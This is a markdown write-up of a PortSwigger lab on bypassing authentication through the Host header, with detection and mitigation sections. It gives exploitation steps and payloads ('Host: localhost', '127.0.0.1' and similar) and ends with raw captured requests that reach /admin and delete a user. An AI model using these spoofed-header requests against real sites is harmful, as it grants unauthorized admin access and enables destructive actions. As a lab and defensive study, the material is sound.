# Host Header Authentication Bypass

## Reference

- PortSwigger Lab:
  [https://portswigger.net/web-security/host-header/exploiting/lab-host-header-authentication-bypass](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-authentication-bypass)


## Vulnerability Overview

- Host Header Authentication Bypass occurs when an application makes authentication or authorization decisions based on the `Host` header.

- If the server trusts this header without validation, an attacker can manipulate it to bypass access controls and gain unauthorized access to protected functionality.


## Root Cause

- Application relies on the `Host` header to determine:

  - Whether a request is internal or external
  
  - Whether the requester is trusted

- No validation or allowlisting of valid hostnames

- Assumption that the `Host` header cannot be attacker-controlled

## Exploitation Steps

### Step 1: Access the Application as a Normal User

- Open the lab URL

- Observe that sensitive endpoints (e.g. `/admin`) are restricted

- Direct access returns 403 Forbidden or Unauthorized

> Example:

```http
GET /admin HTTP/1.1
Host: vulnerable-website.com
```


### Step 2: Intercept the Request in Burp Suite

1. Send the request to Burp Repeater

2. Confirm that access to `/admin` is blocked with the default Host header

### Step 3: Modify the Host Header

- Change the `Host` header to a trusted or internal value:

```http
GET /admin HTTP/1.1
Host: localhost
```

> Other common payloads to test:

```http
Host: 127.0.0.1
Host: internal
Host: admin
Host: trusted.com
```


### Step 4: Observe Authentication Bypass

- The server treats the request as trusted

- Access to the admin panel is granted

- Authentication and authorization checks are bypassed

- Admin interface becomes accessible


### Step 5: Complete the Lab

- Use the exposed admin functionality

- Perform the required admin action (e.g., delete a user)

- Lab is marked as solved


## Impact

Successful exploitation can lead to:

- Authentication bypass

- Unauthorized admin access

- Privileged actions (user deletion, config changes)

- Trust boundary violations

- Full application compromise


## Detection

> [!warning]
> The trust decision here is made on a header that **no default access-log format writes down**. Apache's `combined` and nginx's `combined` record the method, path and status — never the `Host`. So the bypass request and the legitimate request produce the *same* log line, and only the status code differs. Restoring that field is the prerequisite for every signal below.

- **Log the header, then allow-list it.** Add `Host` and `X-Forwarded-Host` to the edge access log and alert on any value outside the canonical set:

```nginx
log_format hostaware '$remote_addr [$time_local] "$request" $status '
                     'host="$http_host" xfh="$http_x_forwarded_host"';
```

```apache
LogFormat "%h %t \"%r\" %>s host=\"%{Host}i\" xfh=\"%{X-Forwarded-Host}i\"" hostaware
```

- **The signal is the status-code flip on an unchanged path.** The same source IP requests `/admin`, receives `403`, and within seconds receives `200` for the identical path — with **no authentication event in between**. Join the web log against the auth log: a privilege transition with no corresponding login or role grant is the bypass, whatever header caused it.

- **Privileged endpoint, internal-looking Host, external source.** `Host: localhost` or `Host: 127.0.0.1` arriving at `/admin` from a public source address is the exact combination to alert on. Neither value has any legitimate reason to be supplied by an internet client on a privileged path.

- **Application audit logs will show an orphaned actor.** Because the bypass grants *trust* rather than a *session*, the destructive action (`/admin/delete?username=carlos`) is performed by a principal the application cannot name — an anonymous or low-privilege session. Alert on any state-changing admin action whose acting session has no admin role attached.

- **Manual testing has a recognisable request fingerprint.** Repeater-driven probing sends the same request repeatedly with only the `Host` line varying, typically with no `Referer` and `Sec-Fetch-Site: none` on a path that a browser would only reach same-site. A burst of `/admin` requests cycling through `localhost`, `127.0.0.1`, `internal`, `admin` is enumeration, not traffic.

- **False-positive shape.** Container health checks, service-mesh sidecars, kube-probes and monitoring agents legitimately send `Host: localhost` or `Host: <pod-IP>` all day. They are separable by source: loopback, the pod CIDR, or the monitoring subnet. Multi-tenant and white-label deployments legitimately carry many Host values — baseline them before the allow-list goes live, or the alert becomes noise you will mute.

## Mitigation

To prevent Host Header authentication bypass:

- Never use the `Host` header for authentication or authorization

- Validate Host headers against a strict allowlist

- Enforce canonical hostnames at the web server or proxy level

- Use network-level controls for internal-only endpoints

- Implement proper access control checks independent of request headers


## Key Takeaway

> Any trust decision based on user-controlled headers is a security risk.
> The `Host` header should only be used for routing—not for authentication.


```bash
GET /admin HTTP/2
Host: localhost
Cookie: session=9ELFGYxdoG1bBQ3CtnmGnvtvZTxGaxHz; _lab=46%7cMCwCFCodA2xQrYepAEebsdj975vgIwQkAhRVLD6E64jJVDNK%2b7IPn%2fMhYCL9Xu2rveChR73VR1Gnoj9amDlRiVx9uUFcknJGf%2fiKNnNs8mkdwzYaRPr90S3ey%2f9AOGRAH5%2fE7b%2bEgtOlRkbEIzh0aqtw3xGhcGKKINrZWCnK3YbNqZM%3d
Cache-Control: max-age=0
Sec-Ch-Ua: "Chromium";v="129", "Not=A?Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.6668.71 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
```

```bash
GET /admin/delete?username=carlos HTTP/2
Host: localhost
Cookie: session=9ELFGYxdoG1bBQ3CtnmGnvtvZTxGaxHz; _lab=46%7cMCwCFCodA2xQrYepAEebsdj975vgIwQkAhRVLD6E64jJVDNK%2b7IPn%2fMhYCL9Xu2rveChR73VR1Gnoj9amDlRiVx9uUFcknJGf%2fiKNnNs8mkdwzYaRPr90S3ey%2f9AOGRAH5%2fE7b%2bEgtOlRkbEIzh0aqtw3xGhcGKKINrZWCnK3YbNqZM%3d
Sec-Ch-Ua: "Chromium";v="129", "Not=A?Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.6668.71 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://0a8d00ca03a3057b801071d30077006a.web-security-academy.net/admin
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
```

## Related
- [[HTTP-Host-Header-Attacks]] — parent host-header attack overview
- [[Basic-Password-Reset-Poisoning]] — related host-header attack
- [[Routing-Based-SSRF]] — host-header routing abuse
- [[hostinject]] — host-header injection tooling
